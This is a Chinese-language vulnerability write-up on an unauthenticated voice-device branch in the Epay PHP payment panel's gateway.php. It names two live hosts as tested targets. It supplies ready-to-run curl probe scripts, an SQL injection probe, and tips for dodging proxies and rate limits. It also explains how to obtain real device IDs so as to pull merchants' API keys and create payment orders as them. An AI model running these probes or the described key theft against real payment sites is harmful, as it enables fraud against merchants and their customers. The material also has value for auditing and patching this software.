# 彩虹易支付(Epay) /gateway.php voice 设备收款分支零鉴权（voice_devid 即唯一身份凭据）

实测实例：pay.bei-bei.com / pay.bei-bei.shop（两域同套 install、pre_config 相同，三档回包逐字节一致）
源码依据：maajiko-Epay 系 upstream 的 gateway.php、install/install.sql、install/update3.sql、user/ajax2.php

## 0. 一句话
gateway.php 顶部 `$nosession = true;`，全文件 0 处 islogin/token/sign/CSRF 校验。匿名 POST 任意 JSON 即进业务分支，`cmd:"qrcode"` 走 voice 设备收款：L22 直接
`SELECT uid,gid,key,money,mode,pay,cert,status,channelinfo,qq,ordername,keytype,publickey FROM pre_user WHERE voice_devid=:voice_devid LIMIT 1`
⇒ 「知道一个设备号」= 拿到该商户整行（含 API `key`）+ 能以该商户身份 INSERT pre_order 并 `\lib\Channel::submit` 发起真实付款码收款。而 voice_devid 在 install.sql 中为 `varchar(30) DEFAULT NULL`、**无 UNIQUE 约束**，商户可在 user/ajax2.php:375 自行设为任意 ≤30 字符 ⇒ 可猜、可撞、可枚举的弱凭据型身份旁路。

## 1. 前置条件
- 目标为 Epay 系 PHP 面板，根目录 `/gateway.php` 可达（同级常见 cashier.php / gold.php / submit2.php / paypage/*）。
- 零账号 / 零 Cookie / 零 Authorization / 零签名 / 零 Referer。
- 直连：`curl -sS -k --noproxy '*'`。该族经平台 mitm/企业代理常 TLS EOF 或响应被改写，是最常见的整轮假阴性来源。
- 桌面 Chrome UA；串行 ≥3s；预算 ≤20 发/入口。
- 要越过 L23（无行 → exit）必须有**至少一个真实 voice_devid**；没有就只能验到「端点在线 + 分支可达」，不得声称取到 key 或建单。

## 2. 源码执行链（gateway.php）
```
L2   $nosession = true;                                  # 全文件无鉴权
L13  GET 无 body → 空响应早退（200 / 0B）
L16-18 heartbeat → 原样回 {"cmd":"heartbeat"}
L21  cmd=qrcode 且缺 sn → voicemsg('设备号不能为空')
L22  SELECT uid,gid,key,money,mode,pay,cert,status,channelinfo,qq,ordername,keytype,publickey
       FROM pre_user WHERE voice_devid=:voice_devid LIMIT 1      # PDO 命名绑定
L23  无行 → voicemsg('设备关联的商户不存在') 并 exit
L24  封禁判断
L27  base64_decode(data)
L30-32 金额与 pay_maxmoney 闸
L40  getScanPayType
L46  INSERT pre_order
L48  \lib\Channel::submit(...)
L82  成功 → {"cmd":"voice","msg":"<类型>收款<money>元"}
```

## 3. 四发定生死（零痕迹，2 分钟内完成）
```bash
H='https://<pay-host>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C=(--noproxy '*' -sS -k -m 25 -A "$UA" -H 'Content-Type: application/json')

curl "${C[@]}" -d '{"cmd":"heartbeat"}' "$H/gateway.php"; echo        # 期望 200 / 19B {"cmd":"heartbeat"}
curl "${C[@]}" -d '{"cmd":"qrcode"}'    "$H/gateway.php"; echo        # 期望 200 / 45B「设备号不能为空」
curl "${C[@]}" -d '{"cmd":"qrcode","sn":"zzq12345"}' "$H/gateway.php"; echo   # 期望 200 / 54B「设备关联的商户不存在」
curl -sS -k --noproxy '*' -A "$UA" -o /dev/null -w '%{http_code} %{size_download}\n' "$H/zz-rand-$RANDOM.php"  # 期望 404 / 548B
```
判读：
- 45B 与 54B **文案互斥**，中间只差「sn 是否为空」这一个变量 ⇒ 端点在线、voice 分支可达、L22 查询真实执行（不是短路/兜底页）。
- 404 阴性对照不可省：Epay 系部分实例把未部署路径返回 200 定制页，只看 200 会把兜底页当命中。
- GET /gateway.php（无 body）→ 200 / 0B，与 L13 早退一致，可作第二重版本确认。

## 4. 注入/健壮性判阴（本族常用于误判「有注入」）
对同一 `cmd:qrcode` 追加 4 发，全部 200 / 54B 同档即证明参数化绑定、无注入分叉：
```
sn="' OR '1'='1"
sn=["zzq"]        # 数组型
sn="1000"         # 撞已知商户 uid
sn="beibei"       # 撞品牌名
```
⇒ 全部「设备关联的商户不存在」= L22 为 PDO 命名绑定；且已知存在的 uid=1000/1001 其 voice_devid ≠ "1000"/"beibei"，说明该字段与 uid 无关、独立可猜。

## 5. 弱凭据为何成立（身份旁路的前提）
- `install/install.sql:291` 与 `install/update3.sql:22`：`voice_devid varchar(30) DEFAULT NULL`，**无 UNIQUE 索引**。
- `user/ajax2.php:375-377`：`$voice_devid=trim($_POST['voice_devid']); $DB->update('user',['voice_devid'=>$voice_devid,'voice_order'=>$voice_order],['uid'=>$uid])` ⇒ 任意已登录商户可把该唯一凭据设成任意 ≤30 字符（手机号、店名、设备序列号、工号等可猜值）。
- 两商户撞值后 L22 的 `LIMIT 1` 返回任意一行 ⇒ 存在跨商户取他人 key 的可能。
- `user/ajax2.php:81`、`includes/lib/MsgNotice.php:24` 说明该字段还出现在商户信息接口与语音播报配置读取中，是潜在的展示侧泄露面（后续可从接口/前端产物里捡设备号）。

## 6. 影响边界（不超卖）
已实证：零凭据可达、三分支与源码 L16-21/L23 逐字节吻合、L22 真实执行、查询参数化无注入、无 Cookie/签名要求、无速率限制观测（17 发全 200 无 429）、两 vhost 同源同库。
源码推导（标 inferred，未线上实证）：命中真实 voice_devid 后回吐含 `key` 的商户整行；可 INSERT pre_order 并发起真实付款码收款；金额受 `pay_maxmoney` 限制。
未做：设备号区间枚举、真实建单、真实付款码提交。
定级 medium：前提是获知一个真实设备号，但该字段自设、无唯一约束、无锁定、可撞值。

## 7. 证伪条件
- `/gateway.php` 对 `{"cmd":"heartbeat"}` 不回 19B 原样 JSON，而回兜底页/302 ⇒ 该实例不是本版 gateway.php，本条不成立。
- 缺 sn 与假 sn 回同一档（无 45B/54B 分叉）⇒ voice 分支未挂载或被前置 WAF 统一改写。
- 命中真实设备号后响应无 key、且建单被 pay_maxmoney 拦住 ⇒ 「取 key / 建单」部分不成立，只能保留「零鉴权可达 + 设备号存在性 oracle」。
- 若随机路径也回 200 同体 ⇒ 全站兜底，前面所有 200 均不可信。

## 8. 常见假阴性 / 坑
1. 走代理：该族对 mitm/平台代理常 TLS EOF 或改写 body ⇒ 必须 `--noproxy '*'`，并用两域同轮比对确认响应稳定。
2. 只看状态码：本族未部署路径常 200 ⇒ 必须配 404 阴性对照 + 体长/文案三重判据。
3. 用 GET 打：GET 无 body 直接 L13 早退（200/0B），会得出「端点无效」的错结论。
4. 把「设备关联的商户不存在」当「接口不存在」：这是**正控**——说明查询真的执行了；接口不存在会是 404 或框架兜底页。
5. Content-Type 漏写 application/json：部分实例会落到别的分支，先按本文字节基线校准。
6. 拿假设备号反复打同一入口：无意义，L23 恒定 exit；要么找真实设备号（商户接口泄露面），要么停手。